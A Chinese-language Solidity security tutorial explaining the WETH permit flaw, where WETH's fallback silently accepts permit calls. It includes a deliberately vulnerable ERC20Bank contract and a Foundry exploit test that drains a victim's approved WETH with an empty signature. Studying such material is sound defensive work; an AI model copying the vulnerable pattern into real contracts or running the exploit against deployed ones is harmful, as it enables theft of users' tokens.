---
title: WETH Permit 攻擊
version: 0.8.26
description: WETH permit 攻擊範例
keywords: [hack, security, weth, permit, 安全漏洞, WETH]
cyfrinLink: https://www.cyfrin.io/glossary/weth-permit-hack-solidity-code-example
---

### 漏洞

大多數 ERC20 代幣都有 `permit` 函數，可以在提供有效簽名的情況下批准一個支出者（spender）。

然而 `WETH` 沒有。令人驚訝的是，當對 `WETH` 呼叫 `permit` 時，這個函數呼叫會執行且不產生任何錯誤。

這是因為當 `permit` 被呼叫時，`WETH` 內部的 `fallback` 函數被執行了。

### 攻擊範例

0. Alice 給予 `ERC20Bank` 無限授權來花費 `WETH`
1. Alice 呼叫 `deposit`，存入 1 WETH 到 `ERC20Bank`
2. 攻擊者呼叫 `depositWithPermit`，傳入空的簽名，將 Alice 的所有代幣轉入 `ERC20Bank`，並記入攻擊者的存款
3. 攻擊者提取所有記入他名下的代幣

### ERC20Bank

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./IERC20Permit.sol";

// ERC20Bank：允許使用者存入代幣並記錄餘額
contract ERC20Bank {
    IERC20Permit public immutable token;
    mapping(address => uint256) public balanceOf; // 使用者存款餘額

    constructor(address _token) {
        token = IERC20Permit(_token);
    }

    // 一般存款：透過 transferFrom 轉入代幣
    function deposit(uint256 _amount) external {
        token.transferFrom(msg.sender, address(this), _amount);
        balanceOf[msg.sender] += _amount;
    }

    // 使用 permit 存款：先呼叫 permit 授權，再呼叫 transferFrom
    // 漏洞：對 WETH 呼叫 permit 不會 revert，因為 WETH 的 fallback 會接收此呼叫
    function depositWithPermit(
        address owner,
        address recipient,
        uint256 amount,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external {
        // 對 WETH 呼叫 permit——不會 revert！WETH 的 fallback 函數被執行
        token.permit(owner, address(this), amount, deadline, v, r, s);
        // 因為 Alice 之前給了無限授權，transferFrom 會成功
        token.transferFrom(owner, address(this), amount);
        balanceOf[recipient] += amount;
    }

    // 提取存款
    function withdraw(uint256 _amount) external {
        balanceOf[msg.sender] -= _amount;
        token.transfer(msg.sender, _amount);
    }
}
```

### 攻擊測試

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test, console2} from "forge-std/Test.sol";
import {WETH} from "../../../src/hacks/weth-permit/WETH.sol";
import {ERC20Bank} from "../../../src/hacks/weth-permit/ERC20Bank.sol";

// Foundry 測試合約：展示 WETH Permit 攻擊
contract ERC20BankExploitTest is Test {
    WETH private weth;
    ERC20Bank private bank;
    address private constant user = address(11);
    address private constant attacker = address(12);

    function setUp() public {
        weth = new WETH();
        bank = new ERC20Bank(address(weth));

        // Alice 存入 WETH 並給予無限授權
        deal(user, 100 * 1e18);
        vm.startPrank(user);
        weth.deposit{value: 100 * 1e18}();    // 將 ETH 包裝成 WETH
        weth.approve(address(bank), type(uint256).max); // 無限授權給 Bank
        bank.deposit(1e18);                    // 存入 1 WETH
        vm.stopPrank();
    }

    function test() public {
        uint256 bal = weth.balanceOf(user);
        vm.startPrank(attacker);
        // 攻擊：傳入空的簽名呼叫 depositWithPermit
        // WETH 的 fallback 接收了 permit 呼叫（不 revert）
        // transferFrom 使用 Alice 的授權成功轉移代幣
        bank.depositWithPermit(user, attacker, bal, 0, 0, "", "");
        bank.withdraw(bal); // 攻擊者提取代幣
        vm.stopPrank();

        assertEq(weth.balanceOf(user), 0, "WETH balance of user");
        assertEq(
            weth.balanceOf(address(attacker)),
            99 * 1e18,
            "WETH balance of attacker"
        );
    }
}
```

### 其他合約

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// IERC20 標準介面
interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender)
        external
        view
        returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address dst, uint256 amount) external returns (bool);
    function transferFrom(address src, address dst, uint256 amount)
        external
        returns (bool);

    event Transfer(address indexed src, address indexed dst, uint256 amount);
    event Approval(
        address indexed owner, address indexed spender, uint256 amount
    );
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./IERC20.sol";

// IERC20Permit 介面：支援鏈下簽名授權
interface IERC20Permit is IERC20 {
    function permit(
        address owner,
        address spender,
        uint256 value,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// ERC20 抽象合約：基本實作
abstract contract ERC20 {
    event Transfer(address indexed from, address indexed to, uint256 amount);
    event Approval(
        address indexed owner, address indexed spender, uint256 amount
    );

    string public name;
    string public symbol;
    uint8 public immutable decimals;

    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance; // 授權額度

    constructor(string memory _name, string memory _symbol, uint8 _decimals) {
        name = _name;
        symbol = _symbol;
        decimals = _decimals;
    }

    function approve(address spender, uint256 amount)
        public
        virtual
        returns (bool)
    {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount)
        public
        virtual
        returns (bool)
    {
        balanceOf[msg.sender] -= amount;
        unchecked {
            balanceOf[to] += amount;
        }
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount)
        public
        virtual
        returns (bool)
    {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            allowance[from][msg.sender] = allowed - amount;
        }
        balanceOf[from] -= amount;
        unchecked {
            balanceOf[to] += amount;
        }
        emit Transfer(from, to, amount);
        return true;
    }

    function _mint(address to, uint256 amount) internal virtual {
        totalSupply += amount;
        unchecked {
            balanceOf[to] += amount;
        }
        emit Transfer(address(0), to, amount);
    }

    function _burn(address from, uint256 amount) internal virtual {
        balanceOf[from] -= amount;
        unchecked {
            totalSupply -= amount;
        }
        emit Transfer(from, address(0), amount);
    }
}
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./ERC20.sol";

// WETH（Wrapped Ether）：ETH 的 ERC20 包裝版本
// 注意：WETH 沒有實作 permit 函數！
contract WETH is ERC20 {
    event Deposit(address indexed account, uint256 amount);
    event Withdraw(address indexed account, uint256 amount);

    constructor() ERC20("Wrapped Ether", "WETH", 18) {}

    // fallback 函數：當呼叫 WETH 上不存在的函數時被執行
    // 這是漏洞的核心——permit() 呼叫不會失敗，而是觸發 deposit()
    fallback() external payable {
        deposit();
    }

    // 存入 ETH 換取 WETH
    function deposit() public payable {
        _mint(msg.sender, msg.value);
        emit Deposit(msg.sender, msg.value);
    }

    // 贖回 ETH
    function withdraw(uint256 amount) external {
        _burn(msg.sender, amount);
        payable(msg.sender).transfer(amount);
        emit Withdraw(msg.sender, amount);
    }
}
```
